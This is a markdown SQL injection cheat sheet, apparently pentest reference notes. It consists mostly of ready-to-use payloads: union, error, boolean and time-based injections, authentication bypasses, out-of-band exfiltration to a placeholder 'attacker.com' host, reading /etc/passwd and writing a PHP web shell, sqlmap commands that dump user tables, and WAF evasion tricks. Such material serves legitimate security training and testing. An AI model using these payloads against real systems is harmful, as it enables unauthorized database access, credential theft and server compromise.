# 💉 SQL Injection

## Overview

SQL Injection occurs when user-supplied input is incorporated into a database query without proper sanitization, allowing an attacker to manipulate the query logic.

---

## Types

### 1. In-Band SQLi
Results are returned directly in the HTTP response.

#### Error-Based
```sql
' AND 1=CONVERT(int, @@version)--
' AND extractvalue(1, concat(0x7e, version()))--
```

#### Union-Based
```sql
-- Step 1: Find number of columns
' ORDER BY 1--
' ORDER BY 2--  (increment until error)

-- Step 2: Find printable columns
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 'a',NULL,NULL--

-- Step 3: Extract data
' UNION SELECT @@version,NULL,NULL--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT username,password,NULL FROM users--
```

### 2. Blind SQLi
No output is returned; must infer results.

#### Boolean-Based
```sql
' AND 1=1--       (True - normal response)
' AND 1=2--       (False - different response)

' AND SUBSTRING(@@version,1,1)='5'--
' AND (SELECT COUNT(*) FROM users)>0--
```

#### Time-Based
```sql
-- MySQL
'; SELECT SLEEP(5)--
' AND SLEEP(5)--

-- MSSQL
'; WAITFOR DELAY '0:0:5'--

-- PostgreSQL
'; SELECT pg_sleep(5)--

-- Oracle
'; dbms_pipe.receive_message(('a'),5)--
```

### 3. Out-of-Band (OOB)
Uses DNS/HTTP channels to exfiltrate data.

```sql
-- MySQL (requires FILE privilege)
' UNION SELECT LOAD_FILE(concat('\\\\',version(),'.attacker.com\\a'))--

-- MSSQL
'; exec master..xp_dirtree '\\attacker.com\share'--
```

---

## Common Injection Points

- `GET` and `POST` parameters
- Cookie values
- HTTP headers (`User-Agent`, `X-Forwarded-For`, `Referer`)
- JSON and XML body data
- Order-by clauses
- Search fields

---

## Detection Payloads

```
'
''
`
')
"))
' OR '1'='1
' OR 1=1--
" OR ""="
-- or #
' OR 1=1#
admin'--
' AND SLEEP(5)--
';WAITFOR DELAY '0:0:5'--
```

---

## Database Fingerprinting

```sql
-- MySQL
' AND 1=1-- (comment style)
@@version
INFORMATION_SCHEMA

-- MSSQL
1; SELECT @@version--
xp_cmdshell

-- PostgreSQL
version()
pg_sleep()

-- Oracle
' OR 1=1--
FROM DUAL
```

---

## Second-Order SQLi

Data is stored safely but later used unsafely in another query. Common in:

- Registration → profile update workflow
- Password change where username is fetched from session then used in query

---

## Authentication Bypass

```sql
admin'--
admin' #
admin'/*
' OR 1=1--
' OR 'x'='x
') OR ('1'='1
```

---

## File Read / Write (MySQL)

```sql
-- Read file (requires FILE privilege)
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL,NULL--

-- Write file (requires FILE privilege + writable directory)
' UNION SELECT '' INTO OUTFILE '/var/www/html/shell.php'--
```

---

## Tools

- **SQLMap** – Automated SQL injection detection and exploitation
- **Ghauri** – Advanced SQLi detection tool
- **Havij** – GUI-based (legacy)

```bash
# Basic SQLMap usage
sqlmap -u "http://target.com/page?id=1" --dbs
sqlmap -u "http://target.com/page?id=1" -D dbname --tables
sqlmap -u "http://target.com/page?id=1" -D dbname -T users --dump

# POST request
sqlmap -u "http://target.com/login" --data="user=admin&pass=test" --dbs

# Cookie injection
sqlmap -u "http://target.com/" --cookie="id=1" --dbs

# Headers
sqlmap -u "http://target.com/" -H "X-Forwarded-For: 1*" --dbs

# With Burp request file
sqlmap -r request.txt --dbs
```

---

## WAF Bypass Techniques

```sql
-- Space alternatives
/**/SELECT/**/
%09 (tab), %0a (newline), %0d (CR)

-- Comment styles
/*!UNION*/ /*!SELECT*/
--+
#

-- Encoding
%27 ('), %22 ("), %3d (=)
URL double encoding: %2527

-- Case variation
SeLeCt, uNiOn

-- HTTP Parameter Pollution
?id=1 UNION/*&id=*/SELECT 1,2,3
```

---

## References

- [PortSwigger SQL Injection Labs](https://portswigger.net/web-security/sql-injection)
- [PayloadsAllTheThings - SQLi](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [HackTricks - SQL Injection](https://book.hacktricks.xyz/pentesting-web/sql-injection)
